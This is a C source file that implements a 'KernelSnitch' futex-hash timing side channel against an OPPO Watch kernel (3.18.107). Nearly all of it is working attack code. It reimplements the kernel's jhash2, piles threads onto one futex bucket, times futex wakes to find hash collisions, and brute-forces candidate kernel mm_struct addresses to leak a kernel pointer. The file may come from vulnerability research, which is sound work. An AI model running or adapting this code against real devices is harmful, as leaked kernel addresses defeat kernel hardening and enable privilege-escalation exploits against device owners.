/*
 * ks32.c - armv7 KernelSnitch mm_struct leak test for OPPO Watch (3.18.107).
 *
 * Futex hash on this kernel (verified from ow19w3.elf):
 *   hash_futex = jhash2({addr & ~0xfff, mm}, 2 words, initval = addr & 0xfff)
 *   hashsize = roundup_pow2(256 * num_possible_cpus) = 1024
 * get_futex_key() for private futexes does NOT fault the address in
 * (key = {address, mm, offset} only), so probe addresses need no mapping.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/syscall.h>
#include <linux/futex.h>

typedef uint32_t u32;

static inline u32 rol32(u32 w, unsigned s) { return (w << (s & 31)) | (w >> ((-s) & 31)); }

static inline u32 jhash2_2(u32 w0, u32 w1, u32 initval) {
    u32 a, b, c;
    a = b = c = 0xdeadbeefu + (2u << 2) + initval;
    a += w0;
    b += w1;
    c ^= b; c -= rol32(b, 14);
    a ^= c; a -= rol32(c, 11);
    b ^= a; b -= rol32(a, 25);
    c ^= b; c -= rol32(b, 16);
    a ^= c; a -= rol32(c, 4);
    b ^= a; b -= rol32(a, 14);
    c ^= b; c -= rol32(b, 24);
    return c;
}

#define HASH_MASK 0x3ffu
static inline u32 fhash(u32 addr, u32 mm) {
    return jhash2_2(addr & ~0xfffu, mm, addr & 0xfffu) & HASH_MASK;
}

static inline int futex_wake_priv(u32 *u) {
    return (int)syscall(__NR_futex, u, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
}

static inline uint64_t now_ns(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000000000ull + (uint64_t)t.tv_nsec;
}

#define PILE_N 512
static volatile u32 pile_word;

static void *piler(void *a) {
    (void)a;
    syscall(__NR_futex, (u32 *)&pile_word, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
    return NULL;
}

#define REP 128
#define LOWAVG 8
static int cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}
static uint64_t measure(u32 addr) {
    uint64_t v[REP];
    for (int i = 0; i < REP; i++) {
        sched_yield();
        uint64_t t0 = now_ns();
        futex_wake_priv((u32 *)(uintptr_t)addr);
        uint64_t t1 = now_ns();
        v[i] = t1 - t0;
    }
    qsort(v, REP, sizeof(v[0]), cmp_u64);
    uint64_t s = 0;
    for (int i = 0; i < LOWAVG; i++) s += v[i];
    return s / LOWAVG;
}

int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    int pile = PILE_N;
    if (argc > 1) pile = atoi(argv[1]);
    printf("[*] ks32: pile=%d hashsize=1024\n", pile);

    pthread_t tids[PILE_N];
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 64 * 1024);
    int made = 0;
    for (int i = 0; i < pile; i++) {
        if (pthread_create(&tids[i], &attr, piler, NULL) != 0) break;
        made++;
    }
    printf("[*] pile threads made=%d\n", made);
    usleep(300000);

    u32 pile_addr = (u32)(uintptr_t)&pile_word;
    uint64_t base1 = measure(0x21000000u);
    uint64_t base2 = measure(0x22000000u);
    uint64_t approx = base1 < base2 ? base1 : base2;
    printf("[*] pile_addr=%08x approx=%llu ns (b1=%llu b2=%llu)\n",
           pile_addr, (unsigned long long)approx,
           (unsigned long long)base1, (unsigned long long)base2);
    printf("[*] pile bucket check: fhash(pile,0)=%x\n", fhash(pile_addr, 0));

    u32 found[8];
    int nf = 0;
    u32 starts[2] = { 0x20000000u, 0x30000000u };
    for (int si = 0; si < 2 && nf < 4; si++) {
        for (u32 i = 2; i < 30000 && nf < 4; i++) {
            u32 addr = starts[si] + i * 0x1000u + ((i * 8u) & 0xfffu);
            uint64_t t = measure(addr);
            if (t > approx * 5) {
                found[nf++] = addr;
                printf("[+] collision %d: addr=%08x t=%llu (x%.1f)\n", nf, addr,
                       (unsigned long long)t, (double)t / (double)approx);
            }
        }
    }
    printf("[*] collisions found=%d\n", nf);
    if (nf < 2) return 0;

    /* brute force: candidate mm_struct must make all found addrs collide */
    uint64_t cands = 0;
    for (u32 cand = 0x80000000u; cand != 0x00000000u; cand += 0x40u) {
        u32 h0 = fhash(found[0], cand);
        int ok = 1;
        for (int k = 1; k < nf; k++) {
            if (fhash(found[k], cand) != h0) { ok = 0; break; }
        }
        if (ok) {
            printf("[+] mm candidate: %08x\n", cand);
            if (++cands > 16) { printf("[!] too many candidates\n"); break; }
        }
    }
    printf("[*] done candidates=%llu\n", (unsigned long long)cands);
    return 0;
}
